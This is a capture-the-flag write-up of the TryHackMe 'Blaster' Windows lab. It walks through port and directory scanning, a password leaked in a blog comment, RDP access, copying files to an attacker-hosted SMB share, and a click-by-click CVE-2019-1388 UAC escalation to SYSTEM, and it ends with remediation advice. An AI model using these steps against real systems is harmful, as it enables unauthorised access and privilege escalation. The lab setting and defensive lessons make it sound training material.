# TryHackMe — Blaster

| | |
|---|---|
| **Platform** | TryHackMe |
| **Difficulty** | Easy |
| **OS** | Windows Server 2016 |
| **Date** | 2026-12-04 |
| **Skills** | Wordlist escalation, credentials leaked in a blog comment, RDP access, Windows enumeration (`whoami /priv`, `/groups`, `systeminfo`), file transfer over SMB, wesng, CVE-2019-1388 UAC certificate dialog |

> Flags and passwords are redacted, following TryHackMe's write-up guidelines.

## Summary

1. Only two ports are open and the web root is the default IIS page. A **larger wordlist** finds `/retro`, which the first wordlist missed entirely.
2. `/retro` is a retro-gaming blog. The author's name gives a username, and one of the post **comments** is the author reminding himself of a word — the password.
3. Those credentials work over **RDP**, giving a full desktop as `Wade`.
4. Wade holds two privileges, is not in Administrators, and the host has exactly **one hotfix installed** since 2019.
5. An out-of-place but legitimately Microsoft-signed `hhupd.exe` sits on the desktop. It is the vehicle for **CVE-2019-1388**: the UAC consent dialog is drawn by a SYSTEM process, its certificate window contains a clickable URL, and the browser that opens inherits SYSTEM. A file dialog from there launches `cmd.exe` as **NT AUTHORITY\SYSTEM**.

## 1. Reconnaissance

```bash
sudo nmap -p- --min-rate 1000 -T4 -oN ports.txt <TARGET>
```

```
Note: Host seems down. If it is really up, but blocking our ping probes, try -Pn
```

Windows commonly blocks ICMP at the firewall, so nmap's host-discovery ping fails and it gives up before scanning. `-Pn` tells it to assume the host is up and scan anyway:

```bash
sudo nmap -p- --min-rate 1000 -T4 -Pn -oN ports.txt <TARGET>
```

```
Not shown: 65533 filtered tcp ports (no-response)
PORT     STATE SERVICE
80/tcp   open  http
3389/tcp open  ms-wbt-server
```

```bash
sudo nmap -p 80,3389 -sV -sC -Pn -oN serveis.txt <TARGET>
```

```
80/tcp   open  http          Microsoft IIS httpd 10.0
|_http-title: IIS Windows Server
| http-methods:
|_  Potentially risky methods: TRACE
|_http-server-header: Microsoft-IIS/10.0
3389/tcp open  ms-wbt-server Microsoft Terminal Services
| ssl-cert: Subject: commonName=RetroWeb
| rdp-ntlm-info:
|   Target_Name: RETROWEB
|   NetBIOS_Computer_Name: RETROWEB
|_  Product_Version: 10.0.14393
```

Two ports and no third-party service. Port 80 serves the stock IIS welcome page with nothing in the HTML source, so everything depends on finding content that is not linked.

## 2. The wordlist is part of the methodology

```bash
gobuster dir -u http://<TARGET> -w /usr/share/wordlists/dirb/common.txt -x asp,aspx,html,txt -o web.txt
```

Nothing. The extensions were right for IIS (`.asp` / `.aspx`, never `.php`), but `common.txt` holds only 4,613 words.

With a web server as the only plausible entry point, an empty result is not a conclusion — it is a statement about the wordlist. The next step up:

```bash
gobuster dir -u http://<TARGET> -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -o web2.txt
```

```
/retro                (Status: 301)
```

Two decisions worth explaining:

- **No extensions on this pass.** The medium list is roughly 220,000 words; multiplying it by four extensions is close to a million requests. Find directories first, then run extensions inside whatever turns up.
- **Threads stay moderate.** IIS handles load fine, but the habit matters: a fragile service can be knocked over by an aggressive scan, costing you the box.

**Dead end:** I was ready to treat port 80 as exhausted after `common.txt` came back empty. The entire machine was behind a directory that list does not contain.

## 3. Credentials in plain sight

`/retro` is a blog about retro gaming and films. Two things stand out without any tooling:

- Every post is signed **"by Wade"** — an author name on a website is a candidate system username.
- One post carries a comment from the author to himself:

```
Leaving myself a note here just in case I forget how to spell it: <redacted>
```

Someone writing down a word so they do not forget how to spell it is, in practice, someone writing down their password.

A WordPress login panel also exists at `/retro/wp-login.php`. That gives two places to try the same credentials, with different payoffs:

| Target | What it gives |
|---|---|
| RDP (3389) | a session on the machine directly |
| WordPress panel | a web admin panel, from which code execution still has to be engineered |

RDP is the shorter road, so it goes first.

```bash
xfreerdp /v:<TARGET> /u:wade /p:'<redacted>' /cert:ignore
```

A full graphical desktop, and `user.txt` on it.

## 4. Enumeration as Wade

### Privileges

```
PS C:\Users\Wade\Desktop> whoami /priv

Privilege Name                 Description                       State
============================== ================================= ========
SeChangeNotifyPrivilege        Bypass traverse checking          Enabled
SeIncreaseWorkingSetPrivilege  Increase a process working set    Disabled
```

Two privileges, one of them disabled. Nothing abusable — no `SeImpersonatePrivilege`, so the service-account "potato" route does not apply.

### Groups

```
PS C:\Users\Wade\Desktop> whoami /groups

Everyone
BUILTIN\Remote Desktop Users
BUILTIN\Users
NT AUTHORITY\REMOTE INTERACTIVE LOGON
NT AUTHORITY\INTERACTIVE
NT AUTHORITY\Authenticated Users
...
Mandatory Label\Medium Mandatory Level
```

Three readings, each of which rules something out:

- **`BUILTIN\Remote Desktop Users`** is why RDP accepted the login at all. A valid account without this membership is rejected by RDP even with the correct password.
- **Not in `BUILTIN\Administrators`.** A UAC bypass module only works on an account that is *already* an administrator, so that whole family is off the table here.
- **`Medium Mandatory Level`** confirms the process is not elevated.

### System state

```
PS C:\Users\Wade\Desktop> systeminfo
```

```
Host Name:         RETROWEB
OS Name:           Microsoft Windows Server 2016 Standard
OS Version:        10.0.14393 N/A Build 14393
Original Install Date:     12/8/2019, 10:50:43 PM
System Manufacturer:       Amazon EC2
Hotfix(s):         1 Hotfix(s) Installed.
                   [01]: KB3192137
```

The line that matters is **`Hotfix(s): 1`**. A Server 2016 installed in December 2019 with a single patch has effectively never been updated. Microsoft ships patches monthly.

**Dead end:** before running any of this, my instinct was to look for a vulnerability in IIS. That was the wrong direction twice over. IIS 10.0 is the current version shipped with Server 2016, not an ancient daemon; and more fundamentally, **the web server was the way in, and I was already in**. Exploiting it again would at best yield the IIS service account. Privilege escalation is about what is on the box, not about re-attacking the front door.

## 5. Getting files off the host

`systeminfo` output needs to reach Kali to be processed. Clipboard redirection failed, even after reconnecting with it explicitly enabled:

```bash
xfreerdp /v:<TARGET> /u:wade /p:'<redacted>' /cert:ignore /clipboard
```

The reliable alternative is to stand up an SMB server on the attacking machine. This is worth knowing independently of this box — it is the standard way to move files **off** a Windows target:

```bash
mkdir -p ~/thm/blaster/share
impacket-smbserver share ~/thm/blaster/share -smb2support
```

`share` is the name the target will see; `-smb2support` is required because modern Windows no longer speaks SMB1.

On the target:

```powershell
systeminfo > C:\Users\Wade\Desktop\sysinfo.txt
copy C:\Users\Wade\Desktop\sysinfo.txt \\<ATTACKER_IP>\share\
```

## 6. wesng, and why I abandoned it

**wesng** (Windows Exploit Suggester: Next Generation) takes `systeminfo` output and lists exploits for the patches that are missing. It is the standalone equivalent of Metasploit's local exploit suggester, with no session required.

```bash
git clone https://github.com/bitsadmin/wesng
cd wesng && python3 wes.py --update
python3 wes.py ~/thm/blaster/share/sysinfo.txt --exploits-only -i "Elevation of Privilege"
```

Both filters are necessary. `--exploits-only` keeps the entries with a public exploit; `-i "Elevation of Privilege"` drops remote code execution and denial of service, which are not what you need once you already have a shell.

```
[-] Missing patches: 3
[+] Done. Displaying 29 of the 7705 vulnerabilities found.
```

**7,705 vulnerabilities**, 29 surviving the filters. That number is a good measurement of how unpatched the host is, and a bad plan of attack:

- **Many of the CVEs are from 2024 and 2025**, years after this image was built. wesng compares patch numbers only; it never touches the target and cannot tell whether the vulnerable component is even present.
- **Most are kernel exploits** — Win32k, CLFS, assorted drivers. They are unstable, frequently need compiling, and a failed attempt can bluescreen the box and cost you the session.
- **Nothing is ranked by likelihood.** Twenty-nine lottery tickets is not a lead.

**Dead end:** this was worth running to learn the tool and to confirm the host is unpatched, but continuing down it would have burned the session with poor odds. I went back to the enumeration checklist instead, to the step I had skipped: *look at what is actually installed and sitting on the desktop*.

## 7. Privilege escalation — CVE-2019-1388

On Wade's desktop, next to nothing else, sits **`hhupd.exe`**. Its properties:

```
File description:  Microsoft® HTML Help Control
Product name:      HTML Help 1.31 Update
Copyright:         Copyright © Microsoft Corp.
Date modified:     11/27/2019
```

A genuine, Microsoft-signed installer. Not malware, not a plant — and that is precisely what makes it useful. Searching the filename alongside "privilege escalation" returns **CVE-2019-1388**, the Windows Certificate Dialog elevation of privilege flaw, patched in November 2019 — the month before this host was built.

### Why it works

It is not a memory corruption bug. It is a broken chain of trust:

1. The UAC consent dialog is **drawn by a process running as SYSTEM**, not as the logged-in user.
2. That dialog lets you inspect the publisher's certificate.
3. The certificate window contains a **clickable URL**.
4. Clicking it launches a browser — spawned by the SYSTEM-level process, and therefore **inheriting SYSTEM**.
5. Any file dialog in that browser can then launch an arbitrary program, also as SYSTEM.

### The chain

1. Right-click `hhupd.exe` → **Run as administrator**. The UAC prompt appears asking for the Administrator password, which is not needed and never gets typed.
2. Click **Show more details**.
3. Click **Show information about the publisher's certificate**.
4. In the certificate window, click the blue hyperlink next to **Issued by**: `VeriSign Commercial Software Publishers CA`.
   **Dead end:** I first went for the **Issuer Statement** button at the bottom of the same tab, which is greyed out on this certificate. The live link is the blue issuer text itself.
5. Internet Explorer opens — running as SYSTEM. The page fails to load for lack of internet, which does not matter; the window is the point.
6. In Internet Explorer, press **Ctrl+S** to open the Save As dialog.
7. Navigate to `C:\Windows\System32`.
8. The *Save as type* dropdown is locked to `Web Archive (*.mht)`, so executables stay hidden. Typing `*.exe` into the **File name** box and pressing Enter forces the dialog to list them anyway.
9. Right-click **`cmd.exe`** → **Open**.

```
C:\Windows\system32> whoami
nt authority\system

C:\Windows\system32> type C:\Users\Administrator\Desktop\root.txt
<redacted>
```

## Attack chain

```
nmap -Pn (ICMP blocked) → 80 (IIS) + 3389 (RDP)
     → gobuster common.txt: nothing
     → gobuster directory-list-2.3-medium: /retro
     → blog author "Wade" = username; a comment to himself = password
     → xfreerdp → desktop session as Wade → user.txt
     → whoami /priv: 2 privileges · /groups: not an Administrator · systeminfo: 1 hotfix since 2019
     → wesng: 29 of 7705 EoP candidates, all low-confidence → abandoned
     → hhupd.exe on the desktop, Microsoft-signed, Nov 2019 → CVE-2019-1388
     → UAC dialog → certificate → issuer hyperlink → IE as SYSTEM
     → Ctrl+S → *.exe filter → right-click cmd.exe → Open → NT AUTHORITY\SYSTEM
```

## Root causes and remediation

| Issue | Fix |
|---|---|
| A password written in a public blog comment | Credentials never belong in content, however casually phrased. This is what password managers are for |
| Author name published alongside a reachable RDP service | Treat public author names as disclosed usernames; do not reuse them for system accounts |
| RDP exposed directly to the network | Put it behind a VPN or a gateway, enforce Network Level Authentication, and apply account lockout |
| One hotfix since December 2019 | Patch. Nothing else on this list matters as much |
| CVE-2019-1388 unpatched | Apply the November 2019 update; it has been available for seven years |
| An installer left on a user's desktop | Remove leftover binaries; they expand the attack surface and some of them, like this one, are a complete escalation path |
| Interactive desktop access for a standard user on a server | Servers should not hand out interactive sessions to ordinary accounts |

## Lessons learned

- **Windows blocks ICMP by default, so `-Pn` is routine against it.** "Host seems down" is not evidence that it is.
- **An empty gobuster result describes your wordlist, not the target.** `common.txt` is a first pass at 4,613 words; the whole machine lived behind a directory it does not contain.
- **Enumerate directories before extensions on a large wordlist**, or the request count explodes.
- **Read the content, not just the status codes.** The username and the password were both plain text on the page, found by reading rather than by any tool.
- **A rejected RDP login does not invalidate credentials, and an accepted one tells you about group membership.** `Remote Desktop Users` is why this worked.
- **`whoami /groups` rules out whole families of attack.** Not being in Administrators removes every UAC bypass from consideration immediately.
- **`Hotfix(s): 1` is one of the most valuable lines in `systeminfo`.**
- **Do not re-attack the service you came in through.** Once you are on the box, escalation is about the box.
- **`impacket-smbserver` is the dependable way to move files off a Windows host** when clipboard redirection will not cooperate.
- **An enormous suggester output is a low-signal result.** 29 unranked kernel exploits, several postdating the host's build, is worse than one anomaly on a desktop — know when to stop and go back to the checklist.
- **A signed, legitimate Microsoft binary can be the whole escalation path.** Legitimacy is not safety; that is the premise behind LOLBAS.
- **`*.exe` in the File name box lists executables** when a Save As dialog refuses to change its file-type filter.
